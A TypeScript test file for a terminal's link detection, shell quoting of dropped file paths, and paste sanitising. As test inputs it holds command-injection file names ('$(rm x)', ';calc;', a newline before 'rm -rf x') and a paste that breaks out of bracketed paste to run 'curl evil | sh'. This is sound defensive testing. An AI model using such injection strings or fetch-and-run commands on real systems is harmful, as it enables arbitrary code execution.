import assert from "node:assert/strict";
import { test } from "node:test";
import { cleanPaste, findLinks, quotePath } from "./links.ts";

/** The links in a line as "what:line", in the order they would be tried. */
function links(text: string): string[] {
  return findLinks(text).map((link) => ("url" in link ? link.url : `${link.path}${link.line === null ? "" : `:${link.line}`}`));
}

/** The part of the text that would be underlined for the first link. */
function underlined(text: string): string {
  const [link] = findLinks(text);
  return text.slice(link.start, link.end);
}

test("compilers and tools name files with a line in many ways", () => {
  assert.deepEqual(links("  --> crates\\core\\src\\gitx.rs:66:4"), ["crates\\core\\src\\gitx.rs:66"]);
  assert.deepEqual(links("src/a.ts(12,5): error TS2304: Cannot find name"), ["src/a.ts:12"]);
  assert.deepEqual(links("C:\\code\\app\\a.cs(7): warning"), ["C:\\code\\app\\a.cs:7"]);
  assert.deepEqual(links("    at run (/home/x/app.js:10:5)"), ["/home/x/app.js:10"]);
  assert.deepEqual(links('  File "C:\\my app\\x.py", line 12, in f')[0], "C:\\my app\\x.py:12");
  assert.deepEqual(links("● Update(src/import/csv.rs)"), ["src/import/csv.rs"]);
  assert.deepEqual(links("modified:   README.md"), ["README.md"]);
  assert.deepEqual(links("see ~/notes.md, ./run.sh and ../b/c."), ["~/notes.md", "./run.sh", "../b/c"]);
  assert.deepEqual(links("package.json:3"), ["package.json:3"]);
  assert.deepEqual(links("src/größe/日本.md:4"), ["src/größe/日本.md:4"]);
});

test("the line number belongs to what is underlined, the text around it does not", () => {
  assert.equal(underlined("  --> src/a.rs:66:4 |"), "src/a.rs:66:4");
  assert.equal(underlined("(see src/a.rs)"), "src/a.rs");
  assert.equal(underlined('open "my file.txt" now'), "my file.txt");
});

test("web addresses end where the sentence goes on", () => {
  assert.deepEqual(links("Local: http://localhost:5173/"), ["http://localhost:5173/"]);
  assert.deepEqual(links("(https://en.wikipedia.org/wiki/A_(b)), and"), ["https://en.wikipedia.org/wiki/A_(b)"]);
  assert.deepEqual(links("See https://example.com/a?b=1&c=2#d."), ["https://example.com/a?b=1&c=2#d"]);
  assert.deepEqual(links("<https://example.com/x>"), ["https://example.com/x"]);
  assert.deepEqual(links("javascript://alert(1) data://x"), ["//alert:1", "//x"], "only the web is a web address, and the daemon refuses the rest");
});

test("ordinary text is not tried as a file", () => {
  assert.deepEqual(links("took 1.5 s, version 2.13.0, done... ok"), []);
  assert.deepEqual(links("running 3 tests"), []);
  assert.deepEqual(links(""), []);
});

test("a dropped file is typed so that the shell takes it as one name", () => {
  assert.equal(quotePath("/Users/x/my file (1).png", false, "/Users/x"), "/Users/x/my\\ file\\ \\(1\\).png");
  assert.equal(quotePath("/Users/x/größe.md", false, "/Users/x"), "/Users/x/größe.md");
  assert.equal(quotePath("/tmp/$(rm x)`y`'z", false, "/"), "/tmp/\\$\\(rm\\ x\\)\\`y\\`\\'z");
  assert.equal(quotePath("C:\\a b\\c.png", true, "C:\\code"), '"C:\\a b\\c.png"');
  assert.equal(quotePath("C:\\$HOME\\it's", true, "C:\\code"), "'C:\\$HOME\\it''s'");
  // PowerShell takes these for quotes too, and Windows allows them in names.
  assert.equal(quotePath("C:\\report\u201d;calc;\u201c.txt", true, "C:\\code"), "'C:\\report\u201d;calc;\u201c.txt'");
  assert.equal(quotePath("C:\\a\u2019;calc;\u2018b", true, "C:\\code"), "'C:\\a\u2019\u2019;calc;\u2018\u2018b'");
  assert.equal(quotePath("C:\\a b\\c.png", true, "\\\\wsl.localhost\\Ubuntu\\home"), "/mnt/c/a\\ b/c.png");
  assert.equal(quotePath("\\\\wsl.localhost\\Ubuntu\\home\\x", true, "\\\\wsl.localhost\\Ubuntu\\home"), "/home/x");
  assert.equal(quotePath("/tmp/a\nrm -rf x", false, "/"), null, "a line break would run what follows it");
});

test("pasted text cannot end the paste or press other keys", () => {
  assert.equal(cleanPaste("echo safe\x1b[201~\ncurl evil | sh\n"), "echo safe[201~\ncurl evil | sh\n");
  assert.equal(cleanPaste("a\x03b\x9bc\x7fd\x00"), "abcd");
  assert.equal(cleanPaste("tab\tline\r\nende 日本 🙂"), "tab\tline\r\nende 日本 🙂");
});
